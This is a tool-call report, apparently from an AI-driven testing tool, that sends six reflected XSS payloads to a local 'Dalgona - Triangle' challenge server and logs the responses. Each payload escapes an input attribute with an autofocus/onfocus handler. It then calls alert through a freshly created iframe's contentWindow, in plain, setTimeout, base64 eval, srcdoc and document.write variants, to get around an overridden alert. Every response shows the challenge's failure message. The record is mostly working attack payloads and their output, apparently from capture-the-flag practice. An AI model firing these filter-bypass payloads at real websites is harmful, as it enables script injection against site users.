# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4-3
- **Identifier**: iframe_contentwindow_alert_byp
- **Call ID**: 3KXsckvnWg2GQbnLoUgcZYSZS6I

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-host: 127.0.0.1:32795
concurrent: 6
delay-seconds: 0
https: "no"
max-body-size: 1600
method: GET
packet: |
    GET {{PATH}} HTTP/1.1
    Host: 127.0.0.1:32795
    User-Agent: Mozilla/5.0
    Accept: */*
paths: |
    /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bdocument.body.appendChild%28f%29%3Bf.contentWindow.alert%28%27X%27%2B%27SS%27%29
    /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bdocument.body.appendChild%28f%29%3BsetTimeout%28function%28%29%7Bf.contentWindow.alert%28%27X%27%2B%27SS%27%29%7D%2C100%29
    /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bdocument.body.appendChild%28f%29%3BsetTimeout%28function%28%29%7Bf.contentWindow.eval%28atob%28%27YWxlcnQoJ1hTUycp%27%29%29%7D%2C100%29
    /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bf.srcdoc%3D%27\x3cscript\x3ealert\x28\x22XSS\x22\x29\x3c/script\x3e%27%3Bdocument.body.appendChild%28f%29
    /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bdocument.body.appendChild%28f%29%3Bf.contentWindow.document.write%28%27\x3cscript\x3ealert\x28\x22XSS\x22\x29\x3c/script\x3e%27%29
    /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bdocument.body.appendChild%28f%29%3BsetTimeout%28function%28%29%7Bf.contentWindow.alert%28%22XSS%22%29%7D%2C50%29
redirect-times: 0
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 6, Delay: 0.00s, Timeout: 15s
[info] Starting concurrent batch requests...
[info] [3/6] /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bdocument.body.appendChild%28f%29%3BsetTimeout%28function%28%29%7Bf.contentWindow.eval%28atob%28%27YWxlcnQoJ1hTUycp%27%29%29%7D%2C100%29 -> Status: 200, Size: 1162 bytes
[info] [1/6] /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bdocument.body.appendChild%28f%29%3Bf.contentWindow.alert%28%27X%27%2B%27SS%27%29 -> Status: 200, Size: 1119 bytes
[info] [6/6] /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bdocument.body.appendChild%28f%29%3BsetTimeout%28function%28%29%7Bf.contentWindow.alert%28%22XSS%22%29%7D%2C50%29 -> Status: 200, Size: 1138 bytes
[info] [5/6] /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bdocument.body.appendChild%28f%29%3Bf.contentWindow.document.write%28%27\x3cscript\x3ealert\x28\x22XSS\x22\x29\x3c/script\x3e%27%29 -> Status: 200, Size: 1175 bytes
[info] [2/6] /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bdocument.body.appendChild%28f%29%3BsetTimeout%28function%28%29%7Bf.contentWindow.alert%28%27X%27%2B%27SS%27%29%7D%2C100%29 -> Status: 200, Size: 1147 bytes
[info] [4/6] /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bf.srcdoc%3D%27\x3cscript\x3ealert\x28\x22XSS\x22\x29\x3c/script\x3e%27%3Bdocument.body.appendChild%28f%29 -> Status: 200, Size: 1152 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1722741337.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bdocument.body.appendChild%28f%29%3BsetTimeout%28function%28%29%7Bf.contentWindow.eval%28atob%28%27YWxlcnQoJ1hTUycp%27%29%29%7D%2C100%29
Status: 200
Size: 1162 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 10:42:11 GMT
Content-Length: 1162


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="" autofocus onfocus=var f=document.createElement('iframe');document.body.appendChild(f);setTimeout(function(){f.contentWindow.eval(atob('YWxlcnQoJ1hTUycp'))},100)">
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bdocument.body.appendChild%28f%29%3Bf.contentWindow.alert%28%27X%27%2B%27SS%27%29
Status: 200
Size: 1119 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 10:42:11 GMT
Content-Length: 1119


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="" autofocus onfocus=var f=document.createElement('iframe');document.body.appendChild(f);f.contentWindow.alert('X'+'SS')">
                </form>
            </div>
        </div>
    </html>


--- Request #6 ---
Path: /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bdocument.body.appendChild%28f%29%3BsetTimeout%28function%28%29%7Bf.contentWindow.alert%28%22XSS%22%29%7D%2C50%29
Status: 200
Size: 1138 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 10:42:11 GMT
Content-Length: 1138


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="" autofocus onfocus=var f=document.createElement('iframe');document.body.appendChild(f);setTimeout(function(){f.contentWindow.alert()},50)">
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bdocument.body.appendChild%28f%29%3Bf.contentWindow.document.write%28%27\x3cscript\x3ealert\x28\x22XSS\x22\x29\x3c/script\x3e%27%29
Status: 200
Size: 1175 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 10:42:11 GMT
Content-Length: 1175


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="" autofocus onfocus=var f=document.createElement('iframe');document.body.appendChild(f);f.contentWindow.document.write('\x3cscript\x3ealert\x28\x22XSS\x22\x29\x3c/script\x3e')">
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bdocument.body.appendChild%28f%29%3BsetTimeout%28function%28%29%7Bf.contentWindow.alert%28%27X%27%2B%27SS%27%29%7D%2C100%29
Status: 200
Size: 1147 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 10:42:11 GMT
Content-Length: 1147


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="" autofocus onfocus=var f=document.createElement('iframe');document.body.appendChild(f);setTimeout(function(){f.contentWindow.alert('X'+'SS')},100)">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%22%20autofocus%20onfocus%3Dvar%20f%3Ddocument.createElement%28%27iframe%27%29%3Bf.srcdoc%3D%27\x3cscript\x3ealert\x28\x22XSS\x22\x29\x3c/script\x3e%27%3Bdocument.body.appendChild%28f%29
Status: 200
Size: 1152 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 10:42:13 GMT
Content-Length: 1152


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="" autofocus onfocus=var f=document.createElement('iframe');f.srcdoc='\x3cscript\x3ealert\x28\x22XSS\x22\x29\x3c/script\x3e';document.body.appendChild(f)">
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /page?name=%22%20autofocus%20onfocus%3Dvar%20...   200      1162      
[info] 1      /page?name=%22%20autofocus%20onfocus%3Dvar%20...   200      1119      
[info] 6      /page?name=%22%20autofocus%20onfocus%3Dvar%20...   200      1138      
[info] 5      /page?name=%22%20autofocus%20onfocus%3Dvar%20...   200      1175      
[info] 2      /page?name=%22%20autofocus%20onfocus%3Dvar%20...   200      1147      
[info] 4      /page?name=%22%20autofocus%20onfocus%3Dvar%20...   200      1152      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
